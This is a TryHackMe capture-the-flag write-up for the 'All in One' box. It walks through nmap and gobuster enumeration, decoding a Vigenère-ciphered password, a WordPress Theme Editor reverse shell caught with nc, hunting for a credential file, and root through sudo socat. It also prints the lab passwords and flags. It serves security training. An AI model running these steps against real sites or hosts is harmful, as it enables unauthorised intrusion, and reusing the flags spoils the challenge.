# TryHackMe — All in One

> **FTP Enumeration | Vigenère Cipher | WordPress User Enumeration | Theme Editor RCE | Credential Hunting | Sudo Socat Privilege Escalation**

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)

> A deliberately multi-path box: a hidden page hints at a Vigenère-ciphered password, a WordPress install falls to the classic Theme Editor RCE, and a hunt through the filesystem for a hidden credential file leads to a user with `sudo` rights over `socat` — a textbook GTFOBins escalation to root.

---

## 🗺️ Attack Path Summary

```
Nmap scan (21, 22, 80)
        │
        ▼
Anonymous FTP → empty, dead end
        │
        ▼
Gobuster → /hackathons (Vigenère-ciphered hint) + /wordpress
        │
        ▼
Vigenère decode (key "KeepGoing") → password "H@ckme@123"
        │
        ▼
wpscan confirms username "elyana" (from blog authorship)
        │
        ▼
wp-login.php: elyana / H@ckme@123 → admin access
        │
        ▼
Theme Editor → inject PHP reverse shell into style.css
        │
        ▼
nc catches shell as www-data
        │
        ▼
/home/elyana/hint.txt → "password is hidden in the system"
        │
        ▼
find / -user elyana → /etc/mysql/conf.d/private.txt
        │
        ▼
su elyana (password E@syR18ght) → USER FLAG (base64-encoded)
        │
        ▼
sudo -l → socat allowed as root (NOPASSWD)
        │
        ▼
sudo socat stdin exec:/bin/bash → ROOT FLAG (base64-encoded)
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.48.143.11
```

<img width="877" height="538" alt="1" src="https://github.com/user-attachments/assets/7ea3c9a6-f16f-41f3-bd69-26125d2ad4ff" />

**Results:**

|  Port  | Service |                     Version                 |
|--------|---------|---------------------------------------------|
| 21/tcp |   ftp   |  vsftpd 3.0.5 — **anonymous login allowed** |
| 22/tcp |   ssh   |       OpenSSH 8.2p1 Ubuntu 4ubuntu0.13      |
| 80/tcp |   http  | Apache httpd 2.4.41 (Ubuntu) — default page |

---

## 2. FTP — Anonymous Login

```bash
ftp 10.48.143.11
```

<img width="638" height="343" alt="2" src="https://github.com/user-attachments/assets/47b1d73a-1649-49a9-a9ee-1a392f366550" />

The directory listing is empty — a dead end for now, but confirms anonymous access is open.

---

## 3. Web Enumeration

```bash
gobuster dir -u http://10.48.143.11 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

<img width="904" height="291" alt="3" src="https://github.com/user-attachments/assets/58c1900d-13f8-46e7-b8c9-03d6fd3f18d4" />

Found `/wordpress/` and an oddly-named `/hackathons` page.

### `/hackathons` — a hidden cipher puzzle

<img width="1184" height="393" alt="4" src="https://github.com/user-attachments/assets/2dd43db9-cf9b-469a-abe8-982837bc26f3" />

"**Vinegar**" is a wordplay hint for **Vigenère** — the second comment (`KeepGoing`) is the cipher key.

### Decoding the hint

<img width="824" height="212" alt="5" src="https://github.com/user-attachments/assets/ccb05ac5-c59d-4170-90bb-119383ba2181" />

A candidate password: `H@ckme@123`.

---

## 4. WordPress Enumeration

<img width="892" height="686" alt="6" src="https://github.com/user-attachments/assets/bade8faa-80b8-4039-9477-a161ee0cdaeb" />

The blog post is authored by **`elyana`** — a likely username to pair with the decoded password.

### Confirming the username

```bash
wpscan --url http://10.48.143.11/wordpress -e u
```

<img width="526" height="85" alt="7-1" src="https://github.com/user-attachments/assets/e90b9fc2-e78e-4edf-a655-09a714bae9e5" />
<img width="710" height="182" alt="7-2" src="https://github.com/user-attachments/assets/5676e9f4-295d-47f2-93bc-ce69d4a67496" />

### Standard directory structure

```bash
gobuster dir -u http://10.48.143.11/wordpress -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
```

<img width="1025" height="331" alt="8" src="https://github.com/user-attachments/assets/01aa631d-15d9-448f-9650-8a1834e71a47" />

```
wp-content/  wp-includes/  wp-admin/
```

---

## 5. Logging Into WordPress

```
http://10.48.143.11/wordpress/wp-login.php
```

<img width="614" height="567" alt="9" src="https://github.com/user-attachments/assets/91553719-102d-487a-bde0-f8ad936643a7" />

Login succeeds — the hidden cipher hint was indeed valid WordPress credentials.

---

## 6. RCE via the Theme Editor

With admin access, WordPress's built-in **Appearance → Theme Editor** allows direct editing of theme PHP/CSS files — a well-known RCE vector when available to an attacker.

<img width="1010" height="484" alt="10" src="https://github.com/user-attachments/assets/032f6dbd-f4dc-4248-8cb6-6f47e64c5192" />

Replaced the contents of the active theme's `style.css` with a PHP reverse shell (pentestmonkey's `php-reverse-shell.php`, IP/port configured for the attacking machine), saved the file, and requested the theme's stylesheet to trigger execution.

### Catching the shell

```bash
nc -lnvp 4444
```

<img width="897" height="204" alt="11" src="https://github.com/user-attachments/assets/b9c68707-0319-47ed-bdfc-25bd319320b7" />

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 7. Hunting for Elyana's Password

<img width="509" height="292" alt="12" src="https://github.com/user-attachments/assets/1e40a44c-9a23-4e23-9c85-7cc2b67ecf59" />

`user.txt` is not readable as `www-data`. A hint file is present:

```bash
cat hint.txt
```

<img width="494" height="62" alt="12-2" src="https://github.com/user-attachments/assets/1e0584f4-1135-49d8-bfd5-064262ae0388" />

```
Elyana's user password is hidden in the system. Find it ;)
```

### Searching the filesystem for files owned by `elyana`

```bash
find / -user elyana 2>/dev/null
```

<img width="574" height="79" alt="13-1" src="https://github.com/user-attachments/assets/5ae1e635-984b-4290-83ed-f1b50080ab06" />
<img width="415" height="66" alt="13-2" src="https://github.com/user-attachments/assets/17f81053-b7eb-4599-a17e-94a91eead4e8" />

A file hiding in plain sight: `/etc/mysql/conf.d/private.txt`.

### Reading the credential file

<img width="538" height="197" alt="14" src="https://github.com/user-attachments/assets/fcc56fc9-eb1e-4a99-a55b-2cbc174a6768" />

```
user: elyana
password: E@syR18ght
```

---

## 8. Escalating to `elyana`

```bash
su elyana
```

<img width="651" height="107" alt="15" src="https://github.com/user-attachments/assets/ee008035-2af7-4c4a-b750-88d50339e9ad" />

```
id
uid=1000(elyana) gid=1000(elyana) groups=1000(elyana),4(adm),27(sudo),108(lxd)
```

`elyana` belongs to both **`sudo`** and **`lxd`** — either is a plausible privilege escalation path.

---

## 9. Capturing the User Flag

```bash
elyana@ip-10-48-143-11:~$ cat user.txt
```

<img width="506" height="71" alt="16" src="https://github.com/user-attachments/assets/73695b8c-8ecc-4898-8498-427485a9264e" />

<img width="715" height="59" alt="16-2" src="https://github.com/user-attachments/assets/fc91612b-96b1-4711-8248-ac5233534919" />

🚩 **User flag:** `THM{49jg666alb5e76shrusn49jg666alb5e76shrusn}`

---

## 10. Privilege Escalation — `sudo`/GTFOBins (`socat`)

```bash
sudo -l
```

<img width="802" height="282" alt="17" src="https://github.com/user-attachments/assets/bfeae442-8c6d-4201-8338-4ec21e707422" />

```
User elyana may run the following commands on ip-10-48-143-11:
    (ALL) NOPASSWD: /usr/bin/socat
```

`socat` is a documented [GTFOBins](https://gtfobins.github.io/gtfobins/socat/) privilege escalation vector — it can spawn an interactive shell directly:

Root access achieved — without needing to touch the `lxd` group membership at all.

---

## 11. Capturing the Root Flag

```bash
cat root.txt
```

<img width="506" height="41" alt="18-1" src="https://github.com/user-attachments/assets/613c1469-1bc2-4682-a202-7fae78674d17" />

```bash
echo '<base64 string>' | base64 -d
```

<img width="691" height="56" alt="18-2" src="https://github.com/user-attachments/assets/61524f00-1fc1-4b3c-973d-1cd8c635024b" />

🚩 **Root flag:** `THM{uem2wigbuem2wigb68sn2j1ospi868sn2j1ospi8}`

---

